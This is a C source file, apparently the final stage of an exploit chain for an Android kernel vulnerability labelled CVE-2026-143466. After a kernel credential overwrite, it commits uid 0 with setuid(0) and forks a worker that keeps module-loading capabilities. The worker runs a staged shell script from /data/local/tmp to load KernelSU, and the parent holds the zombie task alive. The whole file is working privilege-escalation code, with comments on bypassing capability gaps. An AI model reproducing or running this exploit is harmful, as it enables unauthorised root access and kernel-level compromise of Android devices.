/*
 * The CVE-2026-143466 chain's last step: turn the planted root into a real
 * KernelSU load.
 *
 * The engine raises the live cred's capability masks, clears SECBIT_NOROOT and
 * sets the uids; setuid(0) then commits a fresh cred with cred == real_cred.
 * fork() gives the worker its own cred through copy_creds(), and that worker
 * execs /data/local/tmp/ksu_stage.sh, which prints the KSU_LOADED / KSU_STALE /
 * KSU_MISSING lines the app scans.  The parent parks instead of reaping it:
 * the app keeps reading this process's output while the script settles, and
 * the held zombie keeps the uid-0 task alive instead of letting the process
 * vanish the moment the load starts.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/types.h>

#include "uar466.h"
#include "params/uar466_params.h"

void uar466_endgame(unsigned long cred, unsigned long slide)
{
    static const char kStage[] = "/data/local/tmp/ksu_stage.sh";

    fprintf(stderr, "[E] root: cred=%lx slide=%lx uid=%d euid=%d\n", cred,
            slide, (int)getuid(), (int)geteuid());
    fflush(stderr);

    /*
     * The capability write can leave low bits clear when the TCP per-cpu
     * reserve has a residual (e.g. CAP_DAC_OVERRIDE missing).  Root then
     * cannot create a file in /data/local/tmp (0771 shell) or overwrite a
     * shell-owned 0755 stage script.  Replace the path as the launching
     * uid with a 0666 file first, so the root phase only has to open it.
     */
    {
        int fd;

        (void)unlink(kStage);
        fd = open(kStage, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (fd >= 0) {
            (void)fchmod(fd, 0666);
            close(fd);
        }
    }

    /*
     * The engine raises CapPermitted/CapEffective/CapInheritable and CAP_BSET,
     * clears SECBIT_NOROOT and leaves the uids at 2000.  setuid(0) commits a
     * fresh cred with uid/euid/suid 0; handle_privileged_root() then rebuilds
     * permitted from cap_bset | cap_inheritable and sets effective true, so
     * the worker keeps CAP_SYS_MODULE and friends across exec.
     */
    if (geteuid() != 0 && setuid(0) != 0)
    {
        fprintf(stderr, "[E] setuid(0) failed: %s\n", strerror(errno));
        fflush(stderr);
        for (;;)
            pause();
    }
    if (geteuid() != 0)
    {
        fprintf(stderr, "[E] not euid 0; the capability write did not land\n");
        fflush(stderr);
        for (;;)
            pause();
    }

    /*
     * The stage script has to be written now, not earlier: it bakes in the
     * manager's ksud path, which is resolved with `cmd package` while this
     * process is still the launching user.  After this point the worker is
     * uid 0 and pm would answer for root instead.
     */
    if (!timer_ksu_stage_write(uar466_kp.ksu_kmi))
    {
        fprintf(stderr, "[E] cannot write %s: %s\n", kStage, strerror(errno));
        fflush(stderr);
        for (;;)
            pause();
    }

    {
        pid_t w = fork();

        if (w == 0)
        {
            static char *const envp[] = {
                (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
                (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
                (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
                NULL};
            char *const av[] = {(char *)"sh", (char *)kStage, NULL};

            execve("/system/bin/sh", av, envp);
            fprintf(stderr, "[E] exec %s failed: %s\n", kStage,
                    strerror(errno));
            _exit(127);
        }
        if (w < 0)
        {
            fprintf(stderr, "[E] fork failed: %s\n", strerror(errno));
            fflush(stderr);
            for (;;)
                pause();
        }
        fprintf(stderr, "[E] stage worker pid=%d\n", (int)w);
    }

    fflush(stderr);
    fprintf(stderr,
            "[E] stage running; parking without reap (zombie held)\n");
    fflush(stderr);
    for (;;)
        pause();
}
